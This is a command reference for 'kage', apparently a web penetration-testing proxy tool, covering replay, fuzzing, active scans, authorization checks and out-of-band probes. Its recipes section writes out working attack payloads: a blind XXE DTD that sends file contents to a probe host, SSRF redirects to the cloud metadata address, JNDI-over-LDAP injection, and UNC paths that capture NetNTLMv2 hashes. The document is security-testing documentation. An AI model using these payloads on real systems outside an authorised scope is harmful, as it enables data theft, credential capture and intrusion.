# Attack: replay, fuzz, scan, authz, out-of-band

Contents: 1. Replay · 2. Jobs · 3. Checks and findings · 4. Protocols · 5. Encode and compare · 6. Recipes

Sends and jobs hit the target for real: confirm the scope first, and set `kage config set pacer.rps N` for a rate limit.

## 1. Replay
| Task | Command |
|---|---|
| replay | `kage send ID --set-header 'X: y' [--persona P] [--diff ID] [--path /x] [--body B] [--show 2048] [--raw @req.txt]` (request body is `--body`; `--data` sets the project dir; `show` adds fenced `view` response so no extra `show` is needed); `kage diff A B`; `kage http send_group '[{"from":ID},{"from":ID2}]' --mode sequence\|parallel\|single_packet` (2–50 items); `kage http profiles` → use one as `--fingerprint profile:<id>` |

## 2. Jobs
| Task | Command |
|---|---|
| intruder job | `kage job start intruder --from ID --marker VALUE --payloads @list.txt` (or `--example NAME`; `kage intruder examples` lists them, `kage intruder check 'SCRIPT'` compiles a Rhai script without sending); several positions: `--markers '["u","p"]' --attack sniper\|battering_ram\|pitchfork\|cluster_bomb --sets '[["a","b"],"num:1..999:1:4"]'` (generators num/date/chars/null/list/file, `wordlist:NAME` (bundled lists; `kage intruder wordlists` names them), and `url:LIST[:TAG[:ATTACKER[:ALLOWED]]]` from the PortSwigger URL validation bypass cheat sheet (CR/LF sent as %0D/%0A), also as `scan.url_bypass(list, #{tag, attacker, allowed, scheme, max})`; `xss:CATEGORY[:BROWSER[:INTERACTION]]` from the PortSwigger XSS cheat sheet, e.g. `xss:events:chrome:none`, also as `scan.xss_cheatsheet(category, #{browser, interaction, hash, tag, event, context, version, type, csp, max})`), `--process '["prefix:x","encode:url","hash:sha256"]'`, `--grep`/`--extract` regexes → `extra`, `--wait 50` (returns `job.wait` map + `top`; exit 5 = still running); `kage job wait N --timeout 50`; `kage job rows N --sort anomaly [--after CURSOR]`; `kage job restart N` |
| intruder options | `--process skip:REGEX` (drops matching payloads; with prefix/suffix/replace/encode/hash/upper/lower/reverse), `--set-process '[["upper"],["prefix:x"]]'` (rules per payload set, after `--process`), `--follow-redirects on_site\|in_scope\|always [--max-redirects N]` (the row shows the final response, `extra.redirects` the hops; each hop is recorded), `--retries N` (per failed request, default 3), `--grep RE --extract RE`; `job rows` carry `lc` (lines) |
| sequencer | `kage job start sequencer --from ID --cookie SID [--count 1000]`; `kage seq analyze --job N` or `--host H --cookie SID` or `--tokens @t.txt` |
| script job | `kage job start script --source @long.rhai`; `kage job cancel N` |

## 3. Checks and findings
| Task | Command |
|---|---|
| crawl | `kage job start crawl --url https://t.com/ [--max-pages 500 --max-depth 5] [--browser PROFILE] [--persona P]` (scope-bounded; pages recorded as origin `spider`) |
| active checks | `kage job start scan --from ID --host H` runs all built-in checks (`--builtin sqli,xss,xss-stored,xxe,ldap,graphql,…` to pick; `scan.rules` lists them, kind=active, with their issue rules and `scope` — host checks run once per origin): 52 checks over 91 rules incl. stored/blind XSS, XML/SOAP insertion points, JWT, CORS, cache poisoning, hidden files; `--strength low\|medium\|high`; own checks: `--checks dir/` (`fn check(ex)` over `scan.points(ex.id)` / `scan.probe(ex.id, point, payload, #{method, path, set_header, del_header, body, raw})`, returning issue maps with `cwe`, `remediation`); `{{oast:<rule>}}` probe hits are filed under that rule |
| authz matrix | `kage authz matrix --from ID1,ID2 --personas alice,bob` (or `--accounts`); verdicts denied/same/public/differs; leave out the identity the exchange was recorded with, its own `same` row files a false issue; live: `kage job start authz_live --personas alice,bob [--host H] [--methods GET,POST]` replays new traffic as each persona until `kage job cancel N` (not allowed in `kage plan`) |
| out-of-band | `kage oast new [--label L] [--domain D] [--short] [--status N] [--header 'Name: value']... [--body S] [--delay S] [--path P]` (returns `probe`, `domain`, `nonce`, ready `url`, `payloads` http/https/mail/ldap/ftp/smb); `kage oast upload --file F` or `--name N --text S\|--base64 B` (hosts a file, returns its URLs; fetches are hits of a new probe); `kage oast check` (end-to-end server check + one sentence per problem); `kage oast poll [PROBE] [--wait 30] [--shared]` (`unattributed` counts shared hits of no probe; `--shared` lists them); `kage oast ls` (probes with ready URL, hosted file, hits); `kage oast get HIT_ID` (whole request/response and `source`: session, shared, wildcard); `{{oast}}` in any sent request |
| findings | `kage issue ls [--severity medium]`, `issue show N`, `issue add TITLE --severity high --exchange ID [--cwe 79]`, `issue set N --state confirmed`; `kage issue report --format sarif\|json\|md\|html\|pdf --out F [--browser PROFILE]` (pdf needs `--out`) |

## 4. Protocols
| Task | Command |
|---|---|
| WebSocket | `kage ws ls [--all] [--live] [--url U]` (live sockets; `--all` pages recorded ones), `kage ws open URL [--from ID] [--persona P] [--hooks] [--fingerprint source]` (a socket Kage owns), `kage ws send ID '{"op":1}' [--to client] [--binary] [--from-seq N] [--wait MS]`, `kage ws close ID [--to server\|client]`, `kage ws replay URL --messages '…'` (one shot, = `kage http ws`); hold with `icpt on --websocket`; fuzz frames with `kage job start ws_intruder --url U --message '{"q":"x"}' --marker x --payloads @p.txt` |
| API tools | `kage call graphql.introspect '{"url":U,"import":true}'`, `graphql.query`, `graphql.fingerprint`, `grpc.ls`, `grpc.call` (recorded, gated, paced); offline schema: `kage grpc ls --descriptor-set demo.pb`, `kage grpc describe demo.Greeter --descriptor-set demo.pb` (protoc --include_imports --descriptor_set_out; inside the project) |

## 5. Encode and compare
| Task | Command |
|---|---|
| decoder | `kage codec decode TEXT` (smart decode: peels layers, returns the recipe), `kage codec bake TEXT '["base64_encode","url_encode"]'`, `kage codec unbake TEXT RECIPE` (backwards), `kage codec ops` (every recipe helper and `data_arg`: steps like `["aes_cbc_encrypt", KEY, IV]` take their arguments before the data), `kage codec script 'input.to_upper()' TEXT` |
| comparer | `kage compare text A B --unit line|word|byte` (`--b64` for bytes); `--ignore-ws`, `--ignore-case`, `--ignore-headers` (drop up to the first blank line) normalize both sides before a line/word diff (not byte); `kage diff ID1 ID2` compares recorded exchanges |

## 6. Recipes
- **Coverage first**: `kage import spec openapi.json --base-url U` and/or `kage job start crawl --url U`,
  then `kage job start scan --host H` over everything recorded.
- **IDOR / authz**: accounts with roles and tenants (`kage account new … --role admin --tenant a`),
  personas (`kage persona login alice --from ID`), then
  `kage authz matrix --from ALICE_ID1,ALICE_ID2 --accounts bob`; `same` rows are filed as issues.
- **Injection / fuzz**: `kage job start intruder --from ID --marker ORIGINAL --payloads @p.txt`,
  then `kage job rows N --sort anomaly --limit 20` and `kage show` the outliers.
- **Blind / OAST**: `{{oast}}` in a header or body; `kage oast poll` names the carrying exchange.
- **Blind XXE with a hosted DTD** (two probes): `kage oast new --label data` gives the host for the data, then
  `kage oast upload --name x.dtd --text '<!ENTITY % f SYSTEM "file:///etc/hostname"><!ENTITY % e "<!ENTITY &#x25; x SYSTEM '"'"'http://<data-host>/?d=%f;'"'"'>">%e;%x;'`
  gives the DTD's URL; send `<!DOCTYPE x [<!ENTITY % d SYSTEM "<dtd-url>"> %d;]>`. The fetch of the DTD is a hit of the upload's probe,
  the file content one of the data probe. Hosted files are served as downloads (`application/octet-stream`): a page or script for a
  browser goes into `kage oast new --header 'Content-Type: text/html' --body '…'`.
- **SSRF through a redirect answer**: `kage oast new --status 302 --header 'Location: http://169.254.169.254/latest/meta-data/'`
  returns a ready URL; the filter sees the probe's host, a fetcher that follows redirects goes on to the internal address.
- **Names of internal addresses**: `aws.`, `alibaba.`, `oracle.` and `localhost.` directly in front of a domain of the server (not of a
  probe host) resolve to 169.254.169.254, 100.100.100.200, 192.0.0.192 and 127.0.0.1, for filters that look at the URL only. Such a
  lookup names no probe: the proof is what the target answers.
- **JNDI over LDAP**: put `payloads.ldap` (`ldap://<id>.<domain>/<id>`) in `${jndi:…}`: the LDAP search names the id and is a hit of the
  probe, next to the DNS lookup. A bind that carries the id in its user name arrives as a shared hit linked to the probe.
- **UNC paths over SMB**: put `payloads.smb` (`\\<id>.<domain>\share`) in a path a Windows host touches; the DNS lookup of the probe
  host is the proof, the NetNTLMv2 capture a shared hit linked by the id inside it. A capture naming no probe appears only under
  `oast poll --shared` (`unattributed`): strangers scan 445 all day, so link it by source address, time or the captured user name.
- **Short probes** (`kage oast new --short`, server with `-wildcard`): 4-character names for inputs that take few characters.
- **Race / smuggling**: `kage job start intruder --from ID --example race-single-packet-attack`
  (or `smuggle-detect`).
- **WebSocket repeater**: `kage ws open wss://t.com/ws --from HANDSHAKE_ID` (copies the recorded
  handshake headers; prints the socket's `id`), then `kage ws send ID '{"op":"sub"}' --wait 2000`
  (the reply comes back as `reply`), `kage ws messages ID` for the transcript, and
  `kage ws close ID` when done. `--hooks` runs rewrite rules and hooks on its frames.
- **Session tokens**: `kage job start sequencer --from LOGIN_ID --cookie SID --count 2000`, then
  `job show N`: effective bits, FIPS 140-2 results, rating; fewer than 100 samples is indicative only.
- **Findings**: the live passive scan files findings as traffic arrives; triage with `issue set`;
  hand over with `kage issue report --format sarif --out kage.sarif` (CWE tags, remediation).
